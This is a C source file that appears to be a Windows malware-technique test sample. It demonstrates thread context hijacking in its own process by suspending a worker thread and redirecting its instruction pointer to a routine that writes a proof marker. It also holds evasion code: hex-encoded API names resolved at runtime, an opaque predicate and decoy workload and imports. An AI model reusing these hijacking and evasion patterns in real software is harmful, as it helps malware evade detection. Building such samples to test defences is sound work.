
#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

#define SAMPLE_ID      "g2_01_thread_context_hijack"
#define TECHNIQUE_NAME "ThreadContextHijack"

static volatile LONG g_WorkerStarted    = 0;
static volatile LONG g_WorkerLoops      = 0;
static volatile LONG g_StopWorker       = 0;
static volatile LONG g_HijackedExecuted = 0;
static volatile LONG g_ProofResult      = -1;

__attribute__((noinline))
DWORD WINAPI WorkerThreadFunction(LPVOID lpParam) {
    (void)lpParam;
    InterlockedExchange(&g_WorkerStarted, 1);

    while (InterlockedCompareExchange(&g_StopWorker, 0, 0) == 0) {
        InterlockedIncrement(&g_WorkerLoops);
        YieldProcessor();
    }

    return 0;
}

__attribute__((noinline))
DWORD WINAPI HijackedPayloadRoutine(LPVOID lpParam) {
    (void)lpParam;
    InterlockedExchange(&g_HijackedExecuted, 1);
    printf("[+] HijackedPayloadRoutine executing on hijacked thread (TID: %lu)!\n",
           GetCurrentThreadId());

    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    InterlockedExchange(&g_ProofResult, rc);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
    }

    ExitThread(0);
    return 0;
}

typedef HANDLE (WINAPI *pfn_CreateThread_t)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef DWORD (WINAPI *pfn_WaitForSingleObject_t)(HANDLE, DWORD);
typedef BOOL (WINAPI *pfn_CloseHandle_t)(HANDLE);
typedef VOID (WINAPI *pfn_Sleep_t)(DWORD);
typedef DWORD (WINAPI *pfn_SuspendThread_t)(HANDLE);
typedef DWORD (WINAPI *pfn_ResumeThread_t)(HANDLE);
typedef BOOL (WINAPI *pfn_SetThreadContext_t)(HANDLE, const CONTEXT*);
typedef BOOL (WINAPI *pfn_GetThreadContext_t)(HANDLE, LPCONTEXT);

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(void) {
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    /* NATIVE_DYNAMIC_API_RESOLVED */
    char s_k32[] = {0x6b, 0x65, 0x72, 0x6e, 0x65, 0x6c, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00};
    HMODULE h_k32 = LoadLibraryA(s_k32);
    if (!h_k32) return 1;
    char s_CreateThread[] = {0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x54, 0x68, 0x72, 0x65, 0x61, 0x64, 0x00};
    pfn_CreateThread_t pfn_CreateThread = (pfn_CreateThread_t)GetProcAddress(h_k32, s_CreateThread);
    if (!pfn_CreateThread) return 1;
    char s_WaitForSingleObject[] = {0x57, 0x61, 0x69, 0x74, 0x46, 0x6f, 0x72, 0x53, 0x69, 0x6e, 0x67, 0x6c, 0x65, 0x4f, 0x62, 0x6a, 0x65, 0x63, 0x74, 0x00};
    pfn_WaitForSingleObject_t pfn_WaitForSingleObject = (pfn_WaitForSingleObject_t)GetProcAddress(h_k32, s_WaitForSingleObject);
    if (!pfn_WaitForSingleObject) return 1;
    char s_CloseHandle[] = {0x43, 0x6c, 0x6f, 0x73, 0x65, 0x48, 0x61, 0x6e, 0x64, 0x6c, 0x65, 0x00};
    pfn_CloseHandle_t pfn_CloseHandle = (pfn_CloseHandle_t)GetProcAddress(h_k32, s_CloseHandle);
    if (!pfn_CloseHandle) return 1;
    char s_Sleep[] = {0x53, 0x6c, 0x65, 0x65, 0x70, 0x00};
    pfn_Sleep_t pfn_Sleep = (pfn_Sleep_t)GetProcAddress(h_k32, s_Sleep);
    if (!pfn_Sleep) return 1;
    char s_SuspendThread[] = {0x53, 0x75, 0x73, 0x70, 0x65, 0x6e, 0x64, 0x54, 0x68, 0x72, 0x65, 0x61, 0x64, 0x00};
    pfn_SuspendThread_t pfn_SuspendThread = (pfn_SuspendThread_t)GetProcAddress(h_k32, s_SuspendThread);
    if (!pfn_SuspendThread) return 1;
    char s_ResumeThread[] = {0x52, 0x65, 0x73, 0x75, 0x6d, 0x65, 0x54, 0x68, 0x72, 0x65, 0x61, 0x64, 0x00};
    pfn_ResumeThread_t pfn_ResumeThread = (pfn_ResumeThread_t)GetProcAddress(h_k32, s_ResumeThread);
    if (!pfn_ResumeThread) return 1;
    char s_SetThreadContext[] = {0x53, 0x65, 0x74, 0x54, 0x68, 0x72, 0x65, 0x61, 0x64, 0x43, 0x6f, 0x6e, 0x74, 0x65, 0x78, 0x74, 0x00};
    pfn_SetThreadContext_t pfn_SetThreadContext = (pfn_SetThreadContext_t)GetProcAddress(h_k32, s_SetThreadContext);
    if (!pfn_SetThreadContext) return 1;
    char s_GetThreadContext[] = {0x47, 0x65, 0x74, 0x54, 0x68, 0x72, 0x65, 0x61, 0x64, 0x43, 0x6f, 0x6e, 0x74, 0x65, 0x78, 0x74, 0x00};
    pfn_GetThreadContext_t pfn_GetThreadContext = (pfn_GetThreadContext_t)GetProcAddress(h_k32, s_GetThreadContext);
    if (!pfn_GetThreadContext) return 1;

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    DWORD threadId = 0;
    HANDLE hThread = pfn_CreateThread(
        NULL,
        0,
        WorkerThreadFunction,
        NULL,
        0,
        &threadId
    );
    if (!hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Spawned active worker thread (TID: %lu)\n", threadId);

    for (int i = 0; i < 200; i++) {
        if (InterlockedCompareExchange(&g_WorkerLoops, 0, 0) >= 10) {
            break;
        }
        pfn_Sleep(5);
    }

    LONG loopsBefore = InterlockedCompareExchange(&g_WorkerLoops, 0, 0);
    if (InterlockedCompareExchange(&g_WorkerStarted, 0, 0) != 1 || loopsBefore < 10) {
        fprintf(stderr, "[-] Worker thread failed to enter active workload loop (loops=%ld)\n",
                loopsBefore);
        InterlockedExchange(&g_StopWorker, 1);
        pfn_WaitForSingleObject(hThread, 2000);
        pfn_CloseHandle(hThread);
        return EXIT_FAILURE;
    }
    printf("[+] Worker thread confirmed active (completed %ld iterations)\n", loopsBefore);

    if (pfn_SuspendThread(hThread) == (DWORD)-1) {
        fprintf(stderr, "[-] SuspendThread failed: %lu\n", GetLastError());
        InterlockedExchange(&g_StopWorker, 1);
        pfn_WaitForSingleObject(hThread, 2000);
        pfn_CloseHandle(hThread);
        return EXIT_FAILURE;
    }
    printf("[+] Suspended live worker thread mid-execution\n");

    __attribute__((aligned(16))) CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_CONTROL;

    if (!pfn_GetThreadContext(hThread, &ctx)) {
        fprintf(stderr, "[-] GetThreadContext failed: %lu\n", GetLastError());
        pfn_ResumeThread(hThread);
        InterlockedExchange(&g_StopWorker, 1);
        pfn_WaitForSingleObject(hThread, 2000);
        pfn_CloseHandle(hThread);
        return EXIT_FAILURE;
    }
    printf("[+] Captured live Rip: 0x%p (WorkerThreadFunction: 0x%p), Rsp: 0x%p\n",
           (void*)ctx.Rip, (void*)WorkerThreadFunction, (void*)ctx.Rsp);

    ctx.Rsp = (ctx.Rsp & ~0xFULL) - 0x28;
    ctx.Rip = (DWORD64)HijackedPayloadRoutine;

    printf("[+] Redirected thread Rip -> 0x%p (HijackedPayloadRoutine)\n", (void*)ctx.Rip);

    if (!pfn_SetThreadContext(hThread, &ctx)) {
        fprintf(stderr, "[-] SetThreadContext failed: %lu\n", GetLastError());
        pfn_ResumeThread(hThread);
        InterlockedExchange(&g_StopWorker, 1);
        pfn_WaitForSingleObject(hThread, 2000);
        pfn_CloseHandle(hThread);
        return EXIT_FAILURE;
    }

    printf("[*] Resuming thread to trigger hijacked execution...\n");
    if (pfn_ResumeThread(hThread) == (DWORD)-1) {
        fprintf(stderr, "[-] ResumeThread failed: %lu\n", GetLastError());
        InterlockedExchange(&g_StopWorker, 1);
        pfn_WaitForSingleObject(hThread, 2000);
        pfn_CloseHandle(hThread);
        return EXIT_FAILURE;
    }

    DWORD waitResult = pfn_WaitForSingleObject(hThread, 5000);
    if (waitResult != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] Hijacked thread timed out or failed to execute.\n");
        InterlockedExchange(&g_StopWorker, 1);
        pfn_WaitForSingleObject(hThread, 2000);
        pfn_CloseHandle(hThread);
        return EXIT_FAILURE;
    }
    pfn_CloseHandle(hThread);

    if (InterlockedCompareExchange(&g_WorkerStarted, 0, 0) != 1) {
        fprintf(stderr, "[-] FAILURE: Original worker thread never ran before hijack.\n");
        return EXIT_FAILURE;
    }
    if (InterlockedCompareExchange(&g_HijackedExecuted, 0, 0) != 1 ||
        InterlockedCompareExchange(&g_ProofResult, 0, 0) != 0) {
        fprintf(stderr, "[-] FAILURE: Hijacked payload routine did not complete successfully (rc=%ld).\n",
                g_ProofResult);
        return EXIT_FAILURE;
    }

    printf("[+] Thread context hijacking executed successfully. Proof verified.\n");
    return EXIT_SUCCESS;
}
